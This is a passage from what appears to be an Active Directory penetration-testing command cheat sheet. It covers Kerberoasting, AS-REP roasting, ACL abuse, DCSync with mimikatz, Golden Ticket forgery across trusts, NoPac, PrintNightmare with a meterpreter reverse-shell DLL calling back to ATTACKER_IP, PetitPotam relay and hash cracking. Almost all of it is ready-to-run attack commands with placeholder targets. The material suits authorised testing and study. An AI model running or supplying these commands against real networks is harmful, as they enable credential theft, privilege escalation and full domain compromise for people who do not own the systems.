Get-DomainUser * -spn | select samaccountname
```

Get one account's ticket in hashcat format:

```powershell
Get-DomainUser -Identity svc_sql | Get-DomainSPNTicket -Format Hashcat
```

Export all SPN tickets to CSV:

```powershell
Get-DomainUser * -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv .\spn_tickets.csv -NoTypeInformation
```

Check the encryption types an account supports:

```powershell
Get-DomainUser testspn -Properties samaccountname,serviceprincipalname,msds-supportedencryptiontypes
```

Validate a cracked password with NetExec:

```bash
sudo crackmapexec smb DC_IP -u SVC_SQL -p 'RECOVERED_PASSWORD'
```

---

## AS-REP roasting

Get an AS-REP hash for one account (Rubeus):

```powershell
.\Rubeus.exe asreproast /user:ASREP_USER /nowrap /format:hashcat
```

Find pre-authentication-disabled accounts (PowerView):

```powershell
Get-DomainUser -PreauthNotRequired | select samaccountname,userprincipalname,useraccountcontrol | fl
```

Request AS-REP hashes for a list of users (Impacket):

```bash
GetNPUsers.py CORP.LOCAL/ -dc-ip DC_IP -no-pass -usersfile valid_ad_users
```

Crack AS-REP hashes (mode 18200):

```bash
hashcat -m 18200 asrep_hashes.txt /path/to/wordlist.txt
```

---

## ACL enumeration and abuse

Create a credential object for USER_B:

```powershell
$SecPassword = ConvertTo-SecureString 'PASSWORD' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('CORP\USER_B', $SecPassword)
```

Create a secure string for a new password:

```powershell
$USER_C_Password = ConvertTo-SecureString 'NEW_PASSWORD' -AsPlainText -Force
```

Create a credential object for USER_C:

```powershell
$SecPassword = ConvertTo-SecureString 'NEW_PASSWORD' -AsPlainText -Force
$Cred2 = New-Object System.Management.Automation.PSCredential('CORP\USER_C', $SecPassword)
```

Find every ACE that names USER_B (no GUID resolution):

```powershell
Get-DomainObjectACL -Identity * | ? {$_.SecurityIdentifier -eq $sid}
```

Find every ACE that names USER_C, with GUIDs resolved:

```powershell
$sid2 = Convert-NameToSid USER_C
Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $sid2} -Verbose
```

Find every ACE that names USER_D, with GUIDs resolved:

```powershell
$user_d_sid = Convert-NameToSid USER_D
Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $user_d_sid} -Verbose
```

Find the groups a group is nested in:

```powershell
Get-DomainGroup -Identity "Help Desk Level 1" | select memberof
```

Reset USER_C's password with USER_B's credentials (**change**):

```powershell
Set-DomainUserPassword -Identity USER_C -AccountPassword $USER_C_Password -Credential $Cred -Verbose
```

Add USER_C to a group (**change**):

```powershell
Add-DomainGroupMember -Identity 'Help Desk Level 1' -Members 'USER_C' -Credential $Cred2 -Verbose
```

Set a fake SPN on USER_D for targeted Kerberoasting (**change**):

```powershell
Set-DomainObject -Credential $Cred2 -Identity USER_D -SET @{serviceprincipalname='notahacker/LEGIT'} -Verbose
```

Request a ticket for USER_D with Rubeus:

```powershell
.\Rubeus.exe kerberoast /user:USER_D /nowrap
```

Targeted Kerberoast from Linux:

```bash
python3 targetedKerberoast.py -d CORP.LOCAL -u USER_C -p PASS --request-user USER_D
```

Cleanup: remove the fake SPN (**change**):

```powershell
Set-DomainObject -Credential $Cred2 -Identity USER_D -Clear serviceprincipalname -Verbose
```

Cleanup: remove USER_C from the group (**change**):

```powershell
Remove-DomainGroupMember -Identity "Help Desk Level 1" -Members 'USER_C' -Credential $Cred2 -Verbose
```

Confirm the removal:

```powershell
Get-DomainGroupMember -Identity "Help Desk Level 1" | Select MemberName | ? {$_.MemberName -eq 'USER_C'} -Verbose
```

---

## DCSync and mimikatz

Confirm replication rights on the domain object for an account:

```powershell
Get-ObjectAcl "DC=CORP,DC=LOCAL" -ResolveGUIDs | ? { ($_.ObjectAceType -match 'Replication-Get')} | ?{$_.SecurityIdentifier -match $sid} | select AceQualifier, ObjectDN, ActiveDirectoryRights, SecurityIdentifier, ObjectAceType | fl
```

Find accounts that store passwords with reversible encryption:

```powershell
Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} | select samaccountname,useraccountcontrol
```

Start a PowerShell process with the replication account's credentials, without changing the local logon:

```text
runas /netonly /user:CORP\USER_D powershell
```

Enable debug privilege in mimikatz:

```text
mimikatz # privilege::debug
```

DCSync the administrator with mimikatz:

```text
mimikatz # lsadump::dcsync /domain:CORP.LOCAL /user:CORP\administrator
```

---

## Privileged access: RDP, WinRM, MSSQL

Members of Remote Desktop Users on a host:

```powershell
Get-NetLocalGroupMember -ComputerName MS01 -GroupName "Remote Desktop Users"
```

Members of Remote Management Users on a host:

```powershell
Get-NetLocalGroupMember -ComputerName MS01 -GroupName "Remote Management Users"
```

Cypher: users in groups that can use PowerShell remoting to a computer:

```cypher
MATCH p1=shortestPath((u1:User)-[r1:MemberOf*1..]->(g1:Group)) MATCH p2=(u1)-[:CanPSRemote*1..]->(c:Computer) RETURN p2
```

Create a credential object for a remote session:

```powershell
$password = ConvertTo-SecureString "PASSWORD" -AsPlainText -Force
$cred = new-object System.Management.Automation.PSCredential ("CORP\USER_A", $password)
```

Start a remote PowerShell session:

```powershell
Enter-PSSession -ComputerName MS01 -Credential $cred
```

Leave the remote session:

```powershell
Exit-PSSession
```

Connect to WinRM from Linux with Evil-WinRM:

```bash
evil-winrm -i TARGET_IP -u USER_A -p PASSWORD
```

Cypher: users with SQL admin rights on a computer:

```cypher
MATCH p1=shortestPath((u1:User)-[r1:MemberOf*1..]->(g1:Group)) MATCH p2=(u1)-[:SQLAdmin*1..]->(c:Computer) RETURN p2
```

Load PowerUpSQL:

```powershell
Import-Module .\PowerUpSQL.ps1
```

Find SQL instances registered in AD:

```powershell
Get-SQLInstanceDomain
```

Run a query against a SQL instance:

```powershell
Get-SQLQuery -Verbose -Instance "SQL_IP,1433" -username "CORP\USER_E" -password "PASSWORD" -query 'Select @@version'
```

Connect to MSSQL with Windows authentication:

```bash
mssqlclient.py CORP/USER_E@SQL_IP -windows-auth
```

Enable xp_cmdshell (**change**; disable after use):

```text
enable_xp_cmdshell
```

Connect to a host with RDP from Linux (for reference):

```bash
xfreerdp /v:TARGET_IP /u:USER_A /p:PASSWORD
```

---

## Kerberos double hop

Import PowerView from an Evil-WinRM session:

```powershell
import-module .\PowerView.ps1
```

Show cached Kerberos tickets in the current session:

```text
klist
```

Query SPN accounts with a credential object (works around the double hop):

```powershell
get-domainuser -spn -credential $Cred | select samaccountname
```

Connect to a remote host as another account:

```powershell
Enter-PSSession -ComputerName DEV01 -Credential CORP\backup_adm
```

Register a session configuration that runs as another account (elevated console only, **change**):

```powershell
Register-PSSessionConfiguration -Name backup_admsess -RunAsCredential CORP\backup_adm
```

Restart WinRM after registering a configuration (**change**):

```powershell
Restart-Service WinRM
```

Connect with a registered configuration:

```powershell
Enter-PSSession -ComputerName DEV01 -Credential CORP\backup_adm -ConfigurationName backup_admsess
```

---

## Misconfigurations

Check the Print Spooler on a DC:

```powershell
Get-SpoolStatus -ComputerName DC01.CORP.LOCAL
```

Find accounts with descriptions:

```powershell
Get-DomainUser * | Select-Object samaccountname,description | Where-Object {$_.Description -ne $null}
```

Find accounts with PASSWD_NOTREQD:

```powershell
Get-DomainUser -UACFilter PASSWD_NOTREQD | Select-Object samaccountname,useraccountcontrol
```

List the SYSVOL scripts folder:

```powershell
ls \\dc01\SYSVOL\CORP.LOCAL\scripts
```

Search SYSVOL for password keywords:

```powershell
Get-ChildItem -Recurse \\dc01\SYSVOL\CORP.LOCAL | Select-String -Pattern "password","pwd","cred"
```

Decrypt a GPP `cpassword` value:

```bash
gpp-decrypt CPASSWORD
```

Search for GPP autologin passwords with NetExec:

```bash
sudo nxc smb DC_IP -u USER_A -p PASS -M gpp_autologin
```

Dump ADIDNS records to CSV:

```bash
adidnsdump -u CORP\\USER_A ldap://DC_IP
```

Dump ADIDNS records and resolve the unknown ones:

```bash
adidnsdump -u CORP\\USER_A ldap://DC_IP -r
```

Find accounts with pre-authentication disabled:

```powershell
Get-DomainUser -PreauthNotRequired | select samaccountname,userprincipalname,useraccountcontrol | fl
```

Get the GPO display names:

```powershell
Get-DomainGPO | select displayname
Get-GPO -All | Select DisplayName
```

Find GPO ACEs for Domain Users:

```powershell
$sid = Convert-NameToSid "Domain Users"
Get-DomainGPO | Get-ObjectAcl | ?{$_.SecurityIdentifier -eq $sid}
```

Convert a GPO GUID to a name:

```powershell
Get-GPO -Guid GPO_GUID
```

Import the SecurityAssessment script:

```powershell
Import-Module .\SecurityAssessment.ps1
```

---

## Trusts and child-to-parent

Load the AD module:

```powershell
Import-Module activedirectory
```

List every trust:

```powershell
Get-ADTrust -Filter *
```

List trusts with PowerView:

```powershell
Get-DomainTrust
```

Map every trust:

```powershell
Get-DomainTrustMapping
```

Query trust direction and partners with netdom:

```text
netdom query /domain:CORP.LOCAL trust
```

Query domain controllers with netdom:

```text
netdom query /domain:CORP.LOCAL dc
```

Query workstations and servers with netdom:

```text
netdom query /domain:CORP.LOCAL workstation
```

List users in a child domain:

```powershell
Get-DomainUser -Domain CHILD.CORP.LOCAL | select SamAccountName
```

DCSync the child domain's krbtgt:

```bash
secretsdump.py CHILD.CORP.LOCAL/CHILD_ADM@CHILD_DC_IP -just-dc-user CHILD/krbtgt
```

Brute-force the child domain's SID:

```bash
lookupsid.py CHILD.CORP.LOCAL/CHILD_ADM@CHILD_DC_IP | grep "Domain SID"
```

Find the parent's Enterprise Admins entry and its RID:

```bash
lookupsid.py CHILD.CORP.LOCAL/CHILD_ADM@DC_IP | grep -B12 "Enterprise Admins"
```

Forge the Golden Ticket with the parent's SID (**change**: a forged ticket):

```bash
ticketer.py -nthash KRBTGT_HASH -domain CHILD.CORP.LOCAL -domain-sid CHILD_DOMAIN_SID -extra-sid PARENT_ENTERPRISE_ADMINS_SID hacker
```

Point Kerberos at the ticket:

```bash
export KRB5CCNAME=hacker.ccache
```

Shell on the parent DC with Kerberos and no password:

```bash
psexec.py CHILD.CORP.LOCAL/hacker@DC01.CORP.LOCAL -k -no-pass -target-ip DC_IP
```

Automate the whole child-to-parent path (**change**):

```bash
raiseChild.py -target-exec DC_IP CHILD.CORP.LOCAL/CHILD_ADM
```

Check whether SID filtering (quarantine) is set on a trust:

```text
netdom trust CORP.LOCAL /domain:PARTNER.LOCAL /quarantine
```

---

## Cross-forest

Cross-forest Kerberoast list (no tickets):

```bash
GetUserSPNs.py -target-domain PARTNER.LOCAL CORP.LOCAL/USER_B
```

Cross-forest Kerberoast, saving the tickets:

```bash
GetUserSPNs.py -request -target-domain PARTNER.LOCAL CORP.LOCAL/USER_B -outputfile partner_tickets
```

Collect BloodHound data from the partner domain:

```bash
bloodhound-python -d PARTNER.LOCAL -dc DC03.PARTNER.LOCAL -c All -u USER_A@CORP.LOCAL -p PASS
```

List SPN accounts in another domain (PowerView):

```powershell
Get-DomainUser -SPN -Domain PARTNER.LOCAL | select SamAccountName
```

Check an account's group membership in another domain:

```powershell
Get-DomainUser -Domain PARTNER.LOCAL -Identity svc_mssql | select samaccountname,memberof
```

Find foreign members of groups in another domain:

```powershell
Get-DomainForeignGroupMember -Domain PARTNER.LOCAL
```

Convert a foreign SID to its name:

```powershell
Convert-SidToName S-1-5-21-DOMAIN-SID-500
```

Open a session on a DC in another forest with the admin credentials:

```powershell
Enter-PSSession -ComputerName DC03.PARTNER.LOCAL -Credential CORP\administrator
```

Show the remote user and host:

```text
whoami
ipconfig /all
```

---

## Bleeding-edge CVEs

Run the NoPac scanner (see the bleeding-edge page for the full chain):

```bash
sudo python3 scanner.py CORP.LOCAL/USER_A:PASS -dc-ip DC_IP -use-ldap
```

Run NoPac for a shell:

```bash
sudo python3 noPac.py CORP.LOCAL/USER_A:PASS -dc-ip DC_IP -dc-host DC01 -shell --impersonate administrator -use-ldap
```

Run NoPac to dump the domain:

```bash
sudo python3 noPac.py CORP.LOCAL/USER_A:PASS -dc-ip DC_IP -dc-host DC01 --impersonate administrator -use-ldap -dump -just-dc-user CORP/administrator
```

Check for the MS-RPRN and MS-PAR interfaces (PrintNightmare):

```bash
rpcdump.py @DC_IP | egrep 'MS-RPRN|MS-PAR'
```

Build a DLL payload (PrintNightmare):

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ATTACKER_IP LPORT=8080 -f dll > backupscript.dll
```

Serve the payload over SMB:

```bash
sudo smbserver.py -smb2support CompData /path/to/backupscript.dll
```

Run the PrintNightmare exploit:

```bash
sudo python3 CVE-2021-1675.py CORP.LOCAL/USER_A:PASS@DC_IP '\\ATTACKER_IP\CompData\backupscript.dll'
```

Relay NTLM to the AD CS web enrollment page (PetitPotam):

```bash
sudo ntlmrelayx.py -debug -smb2support --target http://CA01.CORP.LOCAL/certsrv/certfnsh.asp --adcs --template DomainController
```

Coerce the DC to authenticate to your host:

```bash
python3 PetitPotam.py ATTACKER_IP DC_IP
```

Request a TGT for a DC machine account from its certificate:

```bash
python3 /opt/PKINITtools/gettgtpkinit.py CORP.LOCAL/DC01$ -pfx-base64 CERT_FROM_RELAY dc01.ccache
```

Set the ccache location:

```bash
export KRB5CCNAME=dc01.ccache
```

DCSync with Kerberos:

```bash
secretsdump.py -just-dc-user CORP/administrator -k -no-pass "DC01$"@DC01.CORP.LOCAL
```

Get the machine account's NT hash:

```bash
python3 /opt/PKINITtools/getnthash.py -key AES_KEY CORP.LOCAL/DC01$
```

DCSync with the NT hash:

```bash
secretsdump.py -just-dc-user CORP/administrator "DC01$"@DC_IP -hashes LM_HASH:NTLM_HASH
```

Request and load a DC TGT from its certificate (Windows):

```powershell
.\Rubeus.exe asktgt /user:DC01$ /certificate:CERT_BASE64 /ptt
```

Load mimikatz (Windows):

```powershell
.\mimikatz.exe
```

---

## Cracking

Crack NetNTLMv2 (Responder captures):

```bash
hashcat -m 5600 captured_hashes.txt /path/to/wordlist.txt
```

Crack Kerberos TGS-REP RC4 (Kerberoast):

```bash
hashcat -m 13100 tickets /path/to/wordlist.txt
```

Crack Kerberos TGS-REP AES-128:

```bash
hashcat -m 19600 tickets /path/to/wordlist.txt
```

Crack Kerberos TGS-REP AES-256:

```bash
hashcat -m 19700 tickets /path/to/wordlist.txt
```

Crack AS-REP RC4:

```bash
hashcat -m 18200 asrep_hashes.txt /path/to/wordlist.txt
```

Show what hashcat has already cracked for a mode:

```bash
hashcat -m 13100 tickets --show
```

Decrypt a GPP cpassword:

```bash
gpp-decrypt CPASSWORD
```

Hash modes not listed here are in the [hashcat modes reference](/methodology/reference/hashcat-modes/).
